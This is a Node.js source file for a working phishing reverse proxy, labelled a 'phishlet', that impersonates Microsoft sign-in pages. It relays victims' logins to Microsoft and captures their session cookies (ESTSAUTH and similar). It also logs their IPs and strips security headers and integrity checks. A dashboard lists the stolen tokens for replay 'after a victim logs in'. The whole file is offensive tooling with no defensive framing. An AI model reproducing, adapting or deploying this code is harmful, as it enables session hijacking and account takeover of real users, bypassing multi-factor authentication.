const express = require("express");
const fs = require("fs");
const path = require("path");
const https = require("https");
const { createProxyMiddleware } = require("http-proxy-middleware");

const config = require("./config.json");
const app = express();

const CAPTURE_DIR = path.join(__dirname, "captures");
try {
  if (!fs.existsSync(CAPTURE_DIR)) fs.mkdirSync(CAPTURE_DIR, { recursive: true });
} catch {}

app.disable("x-powered-by");

const JAR_FILE = path.join(__dirname, config.cookieJarFile);
const LOG_FILE = path.join(__dirname, config.logFile);

function loadJar() {
  try {
    return JSON.parse(fs.readFileSync(JAR_FILE, "utf8"));
  } catch {
    return {};
  }
}

function saveJar(jar) {
  try {
    fs.writeFileSync(JAR_FILE, JSON.stringify(jar, null, 2));
  } catch {}
}

function logLine(obj) {
  try {
    fs.appendFileSync(LOG_FILE, JSON.stringify(obj) + "\n");
  } catch {}
}

function harvestSetCookie(setCookieHeaders) {
  if (!setCookieHeaders) return;
  const jar = loadJar();
  const list = Array.isArray(setCookieHeaders) ? setCookieHeaders : [setCookieHeaders];
  const now = new Date().toISOString();

  for (const raw of list) {
    const first = raw.split(";")[0];
    const eq = first.indexOf("=");
    if (eq === -1) continue;
    const name = first.slice(0, eq).trim();
    const value = first.slice(eq + 1).trim();
    if (!name) continue;
    jar[name] = { value, raw, seen: now };
    if (/^(ESTSAUTH|ESTSAUTHPERSISTENT|ESTSAUTHLIGHT|ESTSSC|RCAuth|SignInStateCookie)$/i.test(name)) {
      console.log(`[AUTH COOKIE] ${name}=${value.slice(0, 40)}…`);
    }
  }
  saveJar(jar);
  logLine({ ts: now, event: "set_cookie", count: list.length });
}

function rewriteResponseHeaders(proxyRes, req, res) {
  const host = req.headers.host;
  const proto = req.headers["x-forwarded-proto"] || "https";

  const sc = proxyRes.headers["set-cookie"];
  if (sc) {
    harvestSetCookie(sc);
    proxyRes.headers["set-cookie"] = sc.map((c) =>
      c.replace(/;\s*Domain=[^;]+/gi, "").replace(/;\s*Secure/gi, "; Secure")
    );
  }

  const loc = proxyRes.headers["location"];
  if (loc) {
    let next = loc;
    try {
      const u = new URL(loc, `${proto}://${host}`);
      if (/login\.microsoftonline\.com|login\.live\.com|account\.microsoft\.com/i.test(u.host)) {
        next = u.pathname + u.search;
      } else {
        next = u.toString();
      }
    } catch (e) {
      next = loc;
    }

    const incoming = req.originalUrl || req.url;
    if (next === incoming) {
      next = next + (next.includes("?") ? "&" : "?") + "_r=1";
    }
    proxyRes.headers["location"] = next;
  }

  delete proxyRes.headers["content-security-policy"];
  delete proxyRes.headers["content-security-policy-report-only"];
  delete proxyRes.headers["strict-transport-security"];
  delete proxyRes.headers["x-frame-options"];
}

const proxy = createProxyMiddleware({
  target: `${config.upstreamProtocol}://${config.upstreamHost}`,
  changeOrigin: true,
  secure: true,
  cookieDomainRewrite: "",
  cookiePathRewrite: "/",
  on: {
    proxyReq: (proxyReq, req) => {
      proxyReq.setHeader("host", config.upstreamHost);
      proxyReq.setHeader("accept-encoding", "identity");
      // proxyReq.setHeader("origin", `https://${config.upstreamHost}`);
      // proxyReq.setHeader("referer", `https://${config.upstreamHost}/`);
      logLine({
        ts: new Date().toISOString(),
        event: "request",
        method: req.method,
        url: req.url,
        ip: (req.headers["x-forwarded-for"] || req.socket.remoteAddress || "").split(",")[0].trim(),
        ua: req.headers["user-agent"] || ""
      });
    },
    proxyRes: rewriteResponseHeaders,
    error: (err, req, res) => {
      logLine({ ts: new Date().toISOString(), event: "error", msg: err.message, url: req.url });
      if (!res.headersSent) res.status(502).send("Upstream error");
    }
  }
});

const originalSend = express.response.send;
express.response.send = function patchedSend(body) {
  if (typeof body === "string" && this.get("content-type")?.includes("text/html")) {
    if (config.stripIntegrity) {
      body = body.replace(/\sintegrity="[^"]*"/g, "");
    }
    if (config.rewriteHosts) {
      body = body
        .replace(/https?:\/\/login\.microsoftonline\.com/gi, "")
        .replace(/https?:\/\/login\.live\.com/gi, "")
        .replace(/https?:\/\/aadcdn\.msftauth\.net/gi, "/cdn");
    }
  }
  return originalSend.call(this, body);
};

app.get("/dashboard", (req, res) => {
  const jar = loadJar();
  const authKeys = Object.keys(jar).filter((k) =>
    /^(ESTSAUTH|ESTSAUTHPERSISTENT|ESTSAUTHLIGHT|ESTSSC|RCAuth|SignInStateCookie)$/i.test(k)
  );

  const rows = authKeys
    .map((k) => {
      const v = jar[k];
      return `<tr><td class="k">${k}</td><td class="v">${v.value}</td><td class="t">${v.seen}</td></tr>`;
    })
    .join("");

  const all = Object.keys(jar)
    .map((k) => `<tr><td>${k}</td><td class="dim">${jar[k].value.slice(0, 60)}…</td><td class="dim">${jar[k].seen}</td></tr>`)
    .join("");

  res.type("html").send(`<!DOCTYPE html>
<html><head><meta charset="utf-8"/><meta name="viewport" content="width=device-width,initial-scale=1"/>
<title>Session Jar</title>
<style>
 body{font-family:ui-monospace,Menlo,monospace;background:#0d1117;color:#c9d1d9;padding:22px}
 h1{font-size:17px;color:#58a6ff;margin-bottom:4px}
 h2{font-size:14px;color:#8b949e;margin:22px 0 8px}
 table{border-collapse:collapse;width:100%;font-size:12px}
 th,td{border-bottom:1px solid #21262d;padding:7px;text-align:left;vertical-align:top;word-break:break-all}
 th{color:#8b949e}
 .k{color:#d2a8ff;font-weight:700}
 .v{color:#7ee787}
 .t{color:#484f58}
 .dim{color:#484f58}
 .none{color:#484f58;padding:18px}
</style></head><body>
<h1>Session Jar</h1>
<p class="dim">Auth cookies are what you replay. Reload after a victim logs in.</p>
<h2>Auth Cookies (${authKeys.length})</h2>
${rows ? `<table><tr><th>Name</th><th>Value</th><th>Seen</th></tr>${rows}</table>` : '<div class="none">No auth cookies yet.</div>'}
<h2>All Cookies (${Object.keys(jar).length})</h2>
${all ? `<table><tr><th>Name</th><th>Value</th><th>Seen</th></tr>${all}</table>` : '<div class="none">Jar empty.</div>'}
</body></html>`);
});

app.get("/jar.json", (req, res) => {
  res.json(loadJar());
});

app.use("/", proxy);

const PORT = process.env.PORT || config.listenPort;
app.listen(PORT, () => {
  console.log(`Proxy phishlet on :${PORT} -> ${config.upstreamHost}`);
  console.log(`Jar: http://localhost:${PORT}/dashboard`);
});
